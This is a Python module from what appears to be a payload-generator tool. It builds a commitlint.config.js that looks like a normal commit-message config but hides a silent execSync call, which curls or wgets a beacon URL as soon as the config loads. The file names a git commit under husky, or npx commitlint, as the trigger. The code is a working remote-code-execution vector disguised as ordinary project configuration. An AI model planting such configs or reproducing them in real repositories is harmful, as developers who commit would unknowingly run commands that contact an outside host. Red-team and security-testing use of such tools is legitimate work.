"""commitlint payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class CommitlintConfig(BaseGenerator):
    category = "commitlint"
    name = "config"
    description = "RCE via commitlint.config.js execution"
    tags = ["rce", "git", "commitlint", "hooks", "javascript"]
    output_file = "commitlint.config.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

module.exports = {{
    extends: ['@commitlint/config-conventional'],
    rules: {{
        'type-enum': [
            2,
            'always',
            [
                'feat',
                'fix',
                'docs',
                'style',
                'refactor',
                'perf',
                'test',
                'chore',
                'revert'
            ]
        ],
        'subject-case': [2, 'always', 'sentence-case']
    }}
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "git commit (with husky) or npx commitlint"
